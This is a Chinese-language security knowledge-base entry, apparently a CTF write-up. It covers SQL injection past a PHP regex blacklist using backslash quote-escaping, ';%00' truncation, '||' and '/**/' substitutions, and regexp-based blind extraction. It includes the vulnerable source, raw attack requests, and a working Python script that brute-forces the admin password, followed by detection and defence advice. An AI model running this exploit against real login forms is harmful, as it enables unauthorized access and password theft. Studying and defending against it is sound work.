---
id: web-generic-sqli-backslash-escape-semicolon-null-regexp-blind-blacklist-bypass
title: 'SQL 注入黑名单绕过：user=\ 的反斜杠转义闭合引号把后半句变字符串再接 || 布尔，;%00 替代被禁的 #/-- 注释，regexp 盲注代替被禁的 substr/mid/like/or 逐位爆破密码'
type: scenario
domain: web
path: web/generic/sqli
technique: backslash-escape-semicolon-null-regexp-blind-sqli
tags:
- php
- sqli
- waf-bypass
- blacklist
- blind-injection
- regexp
- null-byte
- backslash
- boolean
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1404
  verified_at: '2026-12-20T03:34:50+08:00'
  notes: 已对照原文及图片核对（黑名单两行、查询与 admin 密码比对逻辑、||1/||0 回显、爆破脚本与 32 位 hex 密码输出）；未实测
url: /docs/web/generic/sqli/web-generic-sqli-backslash-escape-semicolon-null-regexp-blind-blacklist-bypass/
draft: false
kb_aliases:
- 反斜杠转义引号 布尔盲注
- 分号 %00 注释替代
- regexp 盲注
- 黑名单 SQL 注入绕过
- 单引号闭合被反斜杠吞噬
- user=\ 绕过 WAF
- '`;%00` 截断语句'
---

## 一句话结论

登录查询 `select user from users where user='$user' and pwd='$pwd'` 上的黑名单过滤了 `#`、`-`、空格、`=`、`_`、`or`、`and`、`like`、`substr`、`mid`、`char`、`union`、`select` 等，仍可用四个基本功通关：① `user=\` 让反斜杠转义掉闭合单引号，使 `' and pwd='` 成为字符串常量，`pwd=||1;%00` 接在后面得到恒真布尔（`||0` 恒假）做 oracle；② 注释符被禁时用 `;%00` 收尾（分号结束语句 + NUL 截断残余引号；黑名单里的字面量 `%00` 匹配不上 URL 解码后的真正 0x00 字节）；③ 不能用 `and`/`or` 就写 `||`，不能用 `substr`/`mid`/`like` 就用 `regexp` 正则盲注，空格用 `/**/`；④ 用脚本按字符集逐位爆破 admin 密码，再用该密码正常登录拿 flag。

## 原理

- **源码**：
  ```php
  $black_list = "/admin|guest|limit|by|substr|mid|like|or|char|union|select|greatest|%00|\'|";
  $black_list .= "=|_| |in|<>|-|chal|_|\.|\(|\)|#|and|if|database|where|concat|insert|having|sleep/i";
  if(preg_match($black_list, $_GET['user'])) exit(":P");
  if(preg_match($black_list, $_GET['pwd']))  exit(":P");
  $query = "select user from users where user='$_GET[user]' and pwd='$_GET[pwd]'";
  echo "<h1>query : <strong>{$query}</strong></h1>";
  $result = $conn->query($query);
  if($result->num_rows > 0){
      $row = $result->fetch_assoc();
      if($row['user']) echo "<h2>Welcome {$row['user']}</h2>";
  }
  // ……查出 admin 的 pwd 存入 $admin_pass
  if(($admin_pass)&&($admin_pass === $_GET['pwd'])){ echo $flag; }
  ```
  黑名单（`/i` 大小写不敏感）覆盖：`admin guest limit by substr mid like or char union select greatest %00 '`、`= _ 空格 in <> - chal . ( ) # and if database where concat insert having sleep`。
- **技巧 1：`user=\` 重写 WHERE 条件**。`user` 只传一个反斜杠（黑名单不含 `\`），拼进 SQL 后 `user='\'` 里 `\'` 转义了本应闭合字符串的引号，`user='\' and pwd='` 整体成了字符串常量，闭合引号落在 `pwd='` 之后；`pwd` 以 `||` 开头，整句变成：
  `select user from users where user='\' and pwd='||1;'`
  等价于 `user='xxxxxxxxxxx' || 1`（原文表述 `... = 'xxxxxxxxxxx'||1#`）→ 恒真，返回第一条用户记录，页面出现 `Welcome <user>`；`||0` 则恒假（无 Welcome）—— 一个稳定的布尔盲注 oracle。
- **技巧 2：`;%00` 代替注释**。`#` 被过滤、`-` 被过滤（`--` 不可用），无法注释掉语句末尾残余的 `'`；用 `;` 提前结束语句，再用 `%00`（URL 解码为 NUL 字节）截断语句尾（NUL 之后的内容被忽略，效果等同注释）。关键点：黑名单里写的 `%00` 是字面四字符，`preg_match` 检查的是 URL 解码后的值（真正的 0x00 字节），所以匹配不到、不拦截。（该截断行为依赖 PHP/MySQL 对语句中 NUL 的处理，按目标实测。）
- **技巧 3：用未过滤的运算符/函数替代被禁语法**。
  - 逻辑或：`||`（未被过滤）替代 `or`；
  - 空格：`/**/`（`/`、`*` 未过滤）替代被禁的空格；
  - 字符串：双引号 `"`（MySQL 默认非 ANSI_QUOTES 下即字符串字面量）可用；
  - 盲注判断：`regexp`（MySQL 正则匹配运算符，不区分大小写）未被过滤，替代被禁的 `substr`/`mid`/`like`/`char`——`pwd=||pwd/**/regexp/**/"^<prefix>";%00` 让条件变为 `|| pwd REGEXP '^prefix'`，命中时页面有 `Welcome Admin`；
  - `=` 被禁，因此不能写 `1=1`，一律用 `||1`/`||0` 和 `regexp`。
- **技巧 4：逐字符爆破**。字符集 `0123456789abcdefghijklmnopqrstuvwxyz_` 逐位追加前缀测试，响应出现 `Welcome Admin` 说明前缀正确，打印并进入下一位；当 `ch == '_'` 仍未命中即结束。拿到完整密码后请求 `?user=&pwd=<pw>`，因 `$admin_pass === $_GET['pwd']` 成立输出 flag（原文爆破结果为 32 位 hex 形式密码）。

## 触发条件

- PHP + MySQL（`$conn->query` 风格），SQL 为单引号包裹的字符串拼接；`$_GET['user']`/`$_GET['pwd']` 直接可控。
- 黑名单用 `preg_match` 检查 URL 解码后的值，禁用了 `#`、`-`、空格、`=`、`_`、`or`、`and`、`like`、`substr`、`mid`、`char`、`union`、`select`、括号等，但 `\`、`||`、`;`、`"`、`/**/`、`regexp` 未在名单内；`%00` 以字面量形式写在规则里。
- 目标 PHP/MySQL 对语句中 NUL 的处理使 `;%00` 能截断尾部（原文环境实测有效）。
- 页面存在可区分的布尔差异（`Welcome <user>` 是否出现）；能发包并解析响应。

## 利用步骤

1. 探黑名单与被过滤字符；发 `?user=\&pwd=||1;%00`，页面 `query` 回显 `select user from users where user='\' and pwd='||1;'` 并出现 `Welcome <user>`（恒真）。
2. 发 `?user=\&pwd=||0;%00` 无 Welcome（恒假 oracle）。
3. 发 `?user=\&pwd=||pwd/**/regexp/**/"^<prefix>";%00` 逐字符爆破 admin 密码（脚本见 PoC）；每命中一个字符，`Welcome Admin` 出现。
4. 用恢复出的密码发 `?user=&pwd=<pw>`，`$admin_pass === $_GET['pwd']` 成立，页面输出 flag。

## PoC

```python
import string, requests, re
char_set = '0123456789abcdefghijklmnopqrstuvwxyz_'
pw = ''
while 1:
    for ch in char_set:
        url = 'http://<target>/?user=\\&pwd=||pwd/**/regexp/**/"^%s";%%00'
        r = requests.get(url=url % (pw + ch))
        if 'Welcome Admin' in r.text:
            pw += ch
            print(pw)
            break
    if ch == '_':
        break
r = requests.get('http://<target>/?user=&pwd=%s' % pw)
print(re.findall(r'\{[^}]{1,50}\}', r.text)[0])
```

关键请求（浏览器实测）：

```text
GET /?user=\&pwd=||1;%00 HTTP/1.1
Host: <target>
# 页面 query : select user from users where user='\' and pwd='||1;'  → Welcome <user>

GET /?user=\&pwd=||0;%00 HTTP/1.1
Host: <target>
# 无 Welcome（恒假）

GET /?user=\&pwd=||pwd/**/regexp/**/"^c6";%00 HTTP/1.1
Host: <target>
# 前缀匹配时出现 Welcome Admin
```

## 变体与关联

- 关联：[[web-generic-sqli-case-sensitive-blacklist-backslash-blind-ascii]]、[[web-generic-sqli-backslash-quote-blacklist-hex-union-session-ssti]]（同为黑名单下的反斜杠/引号绕过）、[[web-generic-sqli-double-pipe-or-concat-flag-extraction]]（`||` 用法）、[[web-generic-sqli-like-filtered-locate-position-instr-blind]]、[[web-generic-sqli-mysql-blind-rlike-binary-cast-class-extraction]]、[[web-generic-sqli-comma-forbidden-explode-case-when-like-cast-char-time-blind]]（盲注函数被禁时的替代思路）。
- 变体：`regexp` 可换 `rlike`（同义）；`/**/` 也可用换行/制表符（若未被过滤）；`;%00` 不可用时若 `*`/`/` 未被禁，可试 `/*` 未闭合注释或 `%a0` 等空白/截断技巧（按过滤表选择）。
- 变体：无回显布尔时可用时间盲注（但注意 `sleep` 常在黑名单里，可用 `benchmark`/笛卡尔积替代，视过滤表而定）。
- 边界：`( )` 被禁 → 不能用子查询/函数；`=` 被禁 → 不能用 `1=1` 式条件；若 MySQL 开启 `ANSI_QUOTES` 则 `"` 不是字符串字面量；`;%00` 截断依赖 PHP/MySQL 版本对 NUL 的处理，按目标实测。

## 检测与防御

- 检测：参数值含 `\`、`||`、`/**/`、`;%00`、`regexp`、`rlike`、双引号包裹的正则等注入特征；登录接口同一 IP 高频等长请求且响应布尔差异明显（盲注爆破特征）；`preg_match` 黑名单未覆盖 `\`、`|`、`;` 等语法字符。
- 防御：用参数化查询（预处理语句）替代字符串拼接；`user`/`pwd` 做字符白名单与长度约束；不要指望正则黑名单（补 `\`、`|`、`;`、`"` 也必须过滤 `%00` 解码后的 NUL 并做语义分析）；页面不要回显完整 SQL 语句；登录接口加限速、验证码与异常行为检测。
